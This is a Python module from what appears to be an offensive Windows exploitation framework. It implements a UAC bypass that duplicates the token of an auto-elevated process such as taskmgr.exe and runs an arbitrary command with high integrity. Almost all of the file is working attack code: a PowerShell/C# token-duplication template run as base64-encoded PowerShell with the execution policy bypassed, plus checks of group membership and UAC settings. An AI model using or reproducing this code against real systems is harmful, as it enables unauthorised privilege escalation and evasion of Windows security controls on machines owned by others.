"""
winxploit.modules.escalation.uac.token_duplication - Token Duplication UAC Bypass
==================================================================================

Bypasses UAC by duplicating a token from an auto-elevated high-integrity
process and using it to spawn a new process.

Windows auto-elevates certain signed processes (e.g., ``consent.exe``,
``msconfig.exe``, ``taskmgr.exe``).  If the current user is in the
Administrators group, these processes run with high integrity.  By
opening such a process, duplicating its token, and creating a new
process with the duplicated token, the UAC prompt is bypassed.

Attack flow:
    1. Enumerate running processes to find one with high integrity.
    2. Open the process and its token.
    3. Duplicate the token (``DuplicateTokenEx``).
    4. Create a new process with the duplicated token
       (``CreateProcessWithTokenW``).
    5. The new process inherits the high-integrity token.

Prerequisites:
    - User must be in the local Administrators group.
    - At least one auto-elevated process must be running.
    - ``SeImpersonatePrivilege`` or ``SeDebugPrivilege`` is beneficial.

Compatible OS: Windows 10, Windows 11

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token
               Impersonation/Theft)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Common auto-elevated processes
# ---------------------------------------------------------------------------

_AUTO_ELEVATED_PROCESSES = [
    "taskmgr.exe",
    "msconfig.exe",
    "perfmon.exe",
    "mmc.exe",
    "control.exe",
    "resmon.exe",
    "CompMgmtLauncher.exe",
]

# PowerShell script for token duplication
_PS_TOKEN_DUP_TEMPLATE = r"""
$ErrorActionPreference = 'Stop'

Add-Type @"
using System;
using System.Runtime.InteropServices;

public class TokenDup {{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr hProc, uint access,
        out IntPtr hToken);

    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool DuplicateTokenEx(IntPtr hToken, uint access,
        IntPtr tokenAttr, int impLevel, int tokenType, out IntPtr phNew);

    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool CreateProcessWithTokenW(IntPtr hToken,
        uint logonFlags, string appName, string cmdLine, uint createFlags,
        IntPtr env, string curDir, byte[] si, out byte[] pi);

    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool ImpersonateLoggedOnUser(IntPtr hToken);

    [DllImport("advapi32.dll")]
    public static extern bool RevertToSelf();

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
}}
"@

$PROCESS_QUERY_LIMITED_INFO = 0x1000
$TOKEN_ALL_ACCESS = 0xF01FF
$TOKEN_DUPLICATE = 0x0002
$TOKEN_QUERY = 0x0008
$TOKEN_IMPERSONATE = 0x0004
$SecurityImpersonation = 2
$TokenPrimary = 1

$targetPid = {target_pid}

# Open target process
$hProc = [TokenDup]::OpenProcess($PROCESS_QUERY_LIMITED_INFO, $false, $targetPid)
if ($hProc -eq [IntPtr]::Zero) {{
    Write-Error "OpenProcess failed for PID $targetPid (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    exit 1
}}

# Open process token
$hToken = [IntPtr]::Zero
$ok = [TokenDup]::OpenProcessToken($hProc,
    ($TOKEN_DUPLICATE -bor $TOKEN_IMPERSONATE -bor $TOKEN_QUERY),
    [ref]$hToken)
if (-not $ok) {{
    Write-Error "OpenProcessToken failed (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    [TokenDup]::CloseHandle($hProc)
    exit 1
}}

# Duplicate the token
$hDup = [IntPtr]::Zero
$ok = [TokenDup]::DuplicateTokenEx($hToken, $TOKEN_ALL_ACCESS,
    [IntPtr]::Zero, $SecurityImpersonation, $TokenPrimary, [ref]$hDup)
if (-not $ok) {{
    Write-Error "DuplicateTokenEx failed (err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))"
    [TokenDup]::CloseHandle($hToken)
    [TokenDup]::CloseHandle($hProc)
    exit 1
}}

Write-Output "[+] Token duplicated from PID $targetPid"

# Impersonate the duplicated token
$ok = [TokenDup]::ImpersonateLoggedOnUser($hDup)
if ($ok) {{
    $identity = [System.Security.Principal.WindowsIdentity]::GetCurrent()
    Write-Output "[+] Impersonating: $($identity.Name)"

    # Execute the command
    $output = & cmd.exe /c '{command}' 2>&1
    Write-Output "[+] Command output:"
    Write-Output $output

    [TokenDup]::RevertToSelf() | Out-Null
}} else {{
    Write-Error "ImpersonateLoggedOnUser failed"
}}

# Cleanup handles
[TokenDup]::CloseHandle($hDup) | Out-Null
[TokenDup]::CloseHandle($hToken) | Out-Null
[TokenDup]::CloseHandle($hProc) | Out-Null

Write-Output "[+] Token duplication complete"
"""


class TokenDuplicationBypass(BaseModule):
    """Bypass UAC by duplicating a token from a running high-integrity
    auto-elevated process and using it to execute commands.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/token_duplication"
    description = (
        "UAC bypass via token duplication from auto-elevated "
        "high-integrity process"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html",
    ]
    mitre_attack = ["T1134.001"]
    target_os = ["Windows 10", "Windows 11"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation (PowerShell, payload)",
        "OpenProcess + OpenProcessToken calls",
        "Token duplication (DuplicateTokenEx)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PROCESS",
            description="Auto-elevated process to duplicate token from (or 'auto')",
            option_type=OptionType.STRING,
            required=True,
            default="auto",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with the duplicated (elevated) token",
            option_type=OptionType.STRING,
            required=True,
            default="whoami /all",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for token duplication UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # Look for auto-elevated processes
            elevated_procs = await self._find_elevated_processes(session)
            if not elevated_procs:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        f"{details}. No auto-elevated processes found -- "
                        f"one may need to be launched first"
                    ),
                )

            proc_names = ", ".join(
                sorted({p["name"] for p in elevated_procs})
            )
            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=(
                    f"{details}. Found elevated processes: {proc_names}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Duplicate a token from an elevated process and execute a command."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- Token Duplication")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_process = self.get_option("TARGET_PROCESS")
        command = self.get_option("COMMAND")

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Find elevated process
            output_lines.append("[*] Searching for elevated processes ...")
            elevated_procs = await self._find_elevated_processes(session)

            if elevated_procs:
                output_lines.append(
                    f"[+] Found {len(elevated_procs)} elevated process(es):"
                )
                for proc in elevated_procs[:10]:
                    output_lines.append(
                        f"    PID {proc['pid']:>6}  {proc['name']}"
                    )
                output_lines.append("")
            else:
                output_lines.append(
                    "[!] No elevated processes found, launching one ..."
                )
                # Launch an auto-elevatable process
                await self._exec(
                    session,
                    "cmd.exe /c start /b taskmgr.exe",
                )
                await self._exec(session, "ping -n 2 127.0.0.1 >nul")

                elevated_procs = await self._find_elevated_processes(session)
                if not elevated_procs:
                    return ModuleResult.failure(
                        error="Could not find or launch an elevated process",
                        output="\n".join(output_lines),
                    )
                output_lines.append(
                    f"[+] Launched and found {len(elevated_procs)} elevated process(es)"
                )
                output_lines.append("")

            # Step 2: Select target PID
            target_pid = None
            if target_process.lower() != "auto":
                # Find specific process
                for proc in elevated_procs:
                    if proc["name"].lower() == target_process.lower():
                        target_pid = proc["pid"]
                        break
                if target_pid is None:
                    # Try in all processes
                    all_procs = await self._enumerate_all_processes(session)
                    for proc in all_procs:
                        if proc["name"].lower() == target_process.lower():
                            target_pid = proc["pid"]
                            break
            else:
                # Auto-select best candidate
                preferred = [
                    "taskmgr.exe", "msconfig.exe", "perfmon.exe",
                    "mmc.exe", "resmon.exe",
                ]
                for name in preferred:
                    for proc in elevated_procs:
                        if proc["name"].lower() == name:
                            target_pid = proc["pid"]
                            break
                    if target_pid:
                        break
                if target_pid is None and elevated_procs:
                    target_pid = elevated_procs[0]["pid"]

            if target_pid is None:
                return ModuleResult.failure(
                    error=f"Could not find target process '{target_process}'",
                    output="\n".join(output_lines),
                )

            # Find name for display
            target_name = "unknown"
            for proc in elevated_procs:
                if proc["pid"] == target_pid:
                    target_name = proc["name"]
                    break

            output_lines.append(
                f"[*] Target: {target_name} (PID {target_pid})"
            )
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # Step 3: Perform token duplication
            output_lines.append("[*] Performing token duplication ...")
            dup_result = await self._duplicate_and_execute(
                session, target_pid, command
            )

            if not dup_result["success"]:
                return ModuleResult.failure(
                    error=f"Token duplication failed: {dup_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] {dup_result['details']}")
            if dup_result.get("output"):
                output_lines.append("")
                output_lines.append("[+] Command output:")
                for line in dup_result["output"].splitlines():
                    output_lines.append(f"    {line}")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"TokenDuplication bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "token_duplication",
                "target_process": target_name,
                "target_pid": target_pid,
                "command": command,
                "result": dup_result,
            },
            mitre_techniques_used=["T1134.001"],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Process enumeration
    # ======================================================================

    async def _find_elevated_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Find processes that are likely running with high integrity."""
        # Use PowerShell to check integrity levels

        # Simpler approach: look for known auto-elevated processes
        processes: list[dict[str, Any]] = []
        for proc_name in _AUTO_ELEVATED_PROCESSES:
            stdout, _, rc = await self._exec(
                session,
                f'tasklist /fi "IMAGENAME eq {proc_name}" /fo csv /nh',
            )
            if rc == 0 and stdout:
                for line in stdout.splitlines():
                    line = line.strip().strip('"')
                    if not line or line.lower().startswith("info:"):
                        continue
                    parts = [p.strip('"') for p in line.split('","')]
                    if len(parts) >= 2:
                        try:
                            processes.append({
                                "name": parts[0],
                                "pid": int(parts[1]),
                            })
                        except (ValueError, IndexError):
                            continue

        return processes

    async def _enumerate_all_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Return all running processes as ``{name, pid}``."""
        stdout, _, rc = await self._exec(
            session, "tasklist /fo csv /nh"
        )
        processes: list[dict[str, Any]] = []
        if rc != 0 or not stdout:
            return processes

        for line in stdout.splitlines():
            line = line.strip().strip('"')
            if not line or line.lower().startswith("info:"):
                continue
            parts = [p.strip('"') for p in line.split('","')]
            if len(parts) >= 2:
                try:
                    processes.append({
                        "name": parts[0],
                        "pid": int(parts[1]),
                    })
                except (ValueError, IndexError):
                    continue

        return processes

    # ======================================================================
    # Token duplication
    # ======================================================================

    async def _duplicate_and_execute(
        self,
        session: Any,
        target_pid: int,
        command: str,
    ) -> dict[str, Any]:
        """Perform the token duplication and command execution."""
        safe_command = command.replace("'", "''")

        ps_script = _PS_TOKEN_DUP_TEMPLATE.format(
            target_pid=target_pid,
            command=safe_command,
        )

        import base64
        encoded = base64.b64encode(
            ps_script.encode("utf-16-le")
        ).decode("ascii")

        stdout, stderr, rc = await self._exec(
            session,
            f"powershell.exe -NoProfile -NonInteractive "
            f"-ExecutionPolicy Bypass -EncodedCommand {encoded}",
        )

        if rc != 0:
            return {
                "success": False,
                "error": stderr.strip() or stdout.strip() or f"Exit code {rc}",
                "details": "",
                "output": stdout,
            }

        # Parse impersonated identity
        impersonated_as = ""
        match = re.search(r"Impersonating:\s*(.+)", stdout)
        if match:
            impersonated_as = match.group(1).strip()

        # Extract command output
        cmd_output = ""
        out_match = re.search(
            r"Command output:\s*\n?(.*?)(?:\[\+\] Token duplication|\Z)",
            stdout,
            re.DOTALL,
        )
        if out_match:
            cmd_output = out_match.group(1).strip()

        return {
            "success": True,
            "details": (
                f"Token duplicated from PID {target_pid}"
                + (f" as {impersonated_as}" if impersonated_as else "")
            ),
            "impersonated_as": impersonated_as,
            "output": cmd_output or stdout.strip(),
            "error": "",
        }

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        lower = stdout.lower()
        if "high mandatory level" in lower:
            return False, "Already running with High integrity"
        if "system mandatory level" in lower:
            return False, "Already running as SYSTEM"

        integrity = "Medium" if "medium mandatory level" in lower else "Unknown"

        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
